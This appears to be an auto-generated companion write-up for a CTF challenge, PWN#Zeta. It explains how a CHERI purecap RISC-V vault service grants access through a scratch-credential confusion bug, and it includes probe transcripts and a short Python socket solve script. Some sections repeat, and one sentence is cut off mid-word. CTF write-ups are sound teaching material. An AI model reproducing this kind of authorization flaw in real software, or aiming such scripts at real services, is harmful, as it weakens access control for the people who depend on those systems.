# PWN#Zeta — CHERI purecap vault credential confusion

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE4556831C269030`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWNZETA.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNZETA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#Zeta — 130 points. Get the vault to grant ACCESS GRANTED. The handout is a stripped ELF64 RISC-V executable built for the CHERI purecap ABI (UCB RISC-V, RVC, double-float ABI, interpreter /libexec/ld-elf.so.1, FreeBSD 15 / CheriBSD). The service is a small line-oriented menu: a cosmetic profile section (create, link, rename, destroy) and a vault section (preview, scratch, open).

## Concept

PWN#Zeta — 130 points. Get the vault to grant ACCESS GRANTED. The handout is a stripped ELF64 RISC-V executable built for the CHERI purecap ABI (UCB RISC-V, RVC, double-float ABI, interpreter /libexec/ld-elf.so.1, FreeBSD 15 / CheriBSD). The service is a small line-oriented menu: a cosmetic profile section (create, link, rename, destroy) and a vault section (preview, scratch, open).

## Objective

Reproduce the documented solution for PWN#Zeta — CHERI purecap vault credential confusion and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Handout
- The vault bug
- Exploit
- Exploit (command 2)

## Tools

python, strings, file, ghidra

## Phases

### analysis: Handout

file identifies the target as a purecap CHERI binary: strings recovers the menu and, more importantly, the messages around the vault: The binary is PIE and stripped, and .text is only 0x888 bytes. It imports malloc/free, fgets/fread, printf/puts, strtoul/atoi, and fopen/fclose. Mainstream binutils and Ghidra do not decode the xcheri instructions, but instruction-level reversing is not required for this bug.

Documented artifact:
handle %d created (preview credential, level=%lu)
scratch credential set (level=%lu, not saved anywhere)
ACCESS GRANTED: %s
access denied (level=%lu)
dangling capability, denied
corrupt handle
flag.txt

**Expected:** ELF 64-bit LSB pie executable, UCB RISC-V, RVC, double-float ABI,
version 1 (SYSV), dynamically linked, interpreter /libexec/ld-elf.so.1,
for FreeBSD 15.0 (1500040), FreeBSD-style, stripped

### analysis: The vault bug

Two probes isolate the authorization logic: Every scratch level works — 0, 1, 2, 5, 10, 100 all grant — and any existing handle id can be opened. The handle id still has to exist (vault_open 5 answers bad handle), so the handle-table lookup happens first. The order matters too: vault_preview overwrites the same global slot that vault_scratch writes, which is why the scratch credential has to be installed *after* a handle exists. Root cause: vault_scratch publishes a capability to a transient scr

**Expected:** [5] vault_preview          -> handle 0 created (preview credential, level=1)
[7] vault_open 0           -> access denied (level=1)
...
[5] vault_preview          -> handle 0 created (preview credential, level=1)
[6] vault_scratch 0        -> scratch credential set (level=0, not saved anywhere)
[7] vault_open 0           -> ACCESS GRANTED: <REDACTED_FLAG>
...
[6] vault_scratch 7        -> scratch credential set (level=7, not saved anywhere)
[5] vault_preview          -> handle 0 created (preview credential, level=1)
[7] vault_open 0           -> access denied (level=1)

### exploitation: Exploit

The whole exploit is three menu commands, in this order:

```python
#!/usr/bin/env python3
import re, socket

HOST, PORT = "{target_ip}", 5012

s = socket.create_connection((HOST, PORT), timeout=5)
s.sendall(b"5\n6\n0\n7\n0\n")      # preview -> scratch 0 -> open handle 0

data = b""
s.settimeout(3)
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass

print(re.search(rb"CTF\{[0-9a-f]+\}", data).group().decode())
```

### exploitation: Exploit (command 2)

The whole exploit is three menu commands, in this order:

```bash
python3 solve.py
<REDACTED_FLAG>
```

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWNZETA.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWNZETA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
